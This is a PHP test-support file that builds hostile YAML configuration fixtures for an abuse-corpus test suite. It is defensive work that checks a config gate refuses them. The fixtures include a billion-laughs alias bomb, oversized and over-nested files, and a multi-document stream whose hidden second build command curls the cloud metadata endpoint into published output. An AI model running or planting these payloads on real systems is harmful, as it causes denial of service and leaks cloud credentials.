<?php

// SPDX-FileCopyrightText: 2026 The DocUp contributors
// SPDX-License-Identifier: Apache-2.0

declare(strict_types=1);

namespace Tests\Support;

use App\Config\ConfigRejection;

/**
 * The abuse corpus's `config` fixtures, built in PHP.
 *
 * 🛑 One method per `builder` name in `tests/Fixtures/AbuseCorpus/corpus.json`,
 * and `ConfigCorpusTest` fails if the corpus names one that is missing here —
 * the same contract `HostileArchives` holds for the `archive` family, and for
 * the same reason: a corpus case with no fixture stops running and the suite
 * still reports green.
 *
 * `configs/build_configs.py` was written for these same six fixtures and
 * nothing ever ran it, because neither the application container nor CI has a
 * Python interpreter. The consequence: with no driver, the six `config` cases
 * were the only family in the corpus whose expected identifiers had drifted
 * to names the application cannot produce (`config.too_deep` was authored as
 * `config.max_depth_exceeded`). The family with no test was the family with
 * the wrong expectations, which is not a coincidence — it is the argument for
 * the coverage gate.
 *
 * 🛑 Never hand `yaml_billion_laughs` to a YAML loader with aliases enabled,
 * including in a test harness. It expands to roughly 10^9 nodes. It exists to
 * prove `App\Config\YamlGate` refuses the alias before any expansion, so
 * the only correct thing to do with it is watch it be refused.
 */
final class HostileConfigs
{
    /**
     * Build the named fixture and return its YAML text.
     *
     * @throws \RuntimeException when the corpus names a builder that does not exist
     */
    public static function build(string $builder): string
    {
        $method = 'build'.str_replace(' ', '', ucwords(str_replace('_', ' ', $builder)));

        if (! method_exists(self::class, $method)) {
            throw new \RuntimeException(
                "The abuse corpus names builder [{$builder}], which has no [{$method}] here. "
                .'Add it — a corpus case without a fixture stops running and still reports green.'
            );
        }

        /** @var string */
        return self::{$method}();
    }

    /**
     * Render a corpus case's `input` map as the configuration file it describes.
     *
     * Flat by design: the two `config` cases that carry an `input` rather than a
     * `builder` are each one forbidden key beside `version`, and the point of
     * both is the key's name. A general YAML emitter here would be a second
     * implementation of the thing under test.
     *
     * @param  array<string, scalar>  $input
     */
    public static function fromInput(array $input): string
    {
        $yaml = '';

        foreach ($input as $key => $value) {
            $yaml .= $key.': '.(is_bool($value) ? ($value ? 'true' : 'false') : (string) $value)."\n";
        }

        return $yaml;
    }

    /**
     * `yaml_billion_laughs` — alias expansion bomb (§8.4.9).
     *
     * Nine levels of tenfold expansion. 🛑 This is why §8.4.9 disables aliases
     * outright rather than bounding them: a bound still has to be chosen, and
     * any bound above 1 is exploitable.
     */
    private static function buildYamlBillionLaughs(): string
    {
        $lines = ['version: 2', 'a0: &a0 "docup"'];

        for ($i = 1; $i < 10; $i++) {
            $previous = '*a'.($i - 1);
            $lines[] = sprintf('a%d: &a%d [%s]', $i, $i, implode(', ', array_fill(0, 10, $previous)));
        }

        $lines[] = 'build:';
        $lines[] = '  os: ubuntu-24.04';
        $lines[] = '  tools: {python: "3.12"}';
        $lines[] = 'boom: *a9';

        return implode("\n", $lines)."\n";
    }

    /**
     * `yaml_alias_after_block_scalar` — an alias the line scan could not see
     * (RM-594): it misplaced the `|` scalar's column and read every later
     * sibling as text.
     */
    private static function buildYamlAliasAfterBlockScalar(): string
    {
        return "version: 2\nx:\n- a: |\n    text\n  b: &b [1, 2]\n  c: *b\n";
    }

    /** `yaml_alias_after_bar` — a line that merely ends in `|` hid the next lines the same way (RM-594). */
    private static function buildYamlAliasAfterBar(): string
    {
        return "version: 2\nx:\n- a: foo |\n  b: &b [1, 2]\n  c: *b\n";
    }

    /** `yaml_depth_40` — 40 levels of nesting against a documented limit of 32. */
    private static function buildYamlDepth40(): string
    {
        $lines = ['version: 2'];

        for ($i = 0; $i < 40; $i++) {
            $lines[] = str_repeat('  ', $i).'k'.$i.':';
        }

        $lines[] = str_repeat('  ', 40).'leaf: true';

        return implode("\n", $lines)."\n";
    }

    /**
     * `yaml_256kb_plus` — roughly 300 KiB against a cap of 256 KiB.
     *
     * Built rather than stored: a 300 KiB fixture in the repository is 300 KiB
     * of nothing, and the cap it is measured against is
     * {@see ConfigRejection::MAX_BYTES}, so building from that constant keeps
     * the fixture over the cap if the cap ever moves.
     */
    private static function buildYaml256kbPlus(): string
    {
        $lines = ['version: 2', 'build:', '  os: ubuntu-24.04', '  tools: {python: "3.12"}', 'padding:'];
        $filler = str_repeat('x', 96);

        $entries = (int) ceil(ConfigRejection::MAX_BYTES / 110) + 200;

        for ($i = 0; $i < $entries; $i++) {
            $lines[] = sprintf('  - "%06d %s"', $i, $filler);
        }

        return implode("\n", $lines)."\n";
    }

    /**
     * `yaml_multi_document` — two documents in one stream (§8.4.9).
     *
     * A parser reading only the first would miss the second, so a reviewer and
     * the builder could disagree about what the configuration says. The second
     * document here is the reason that matters: it reaches for the cloud
     * metadata endpoint.
     */
    private static function buildYamlMultiDocument(): string
    {
        return "version: 2\n"
            ."build:\n"
            ."  os: ubuntu-24.04\n"
            ."  tools: {python: \"3.12\"}\n"
            ."mkdocs:\n"
            ."  configuration: mkdocs.yml\n"
            ."---\n"
            ."version: 2\n"
            ."build:\n"
            ."  commands:\n"
            .'    - curl http://169.254.169.254/latest/meta-data/ -o $DOCUP_OUTPUT/html/index.html'."\n";
    }
}
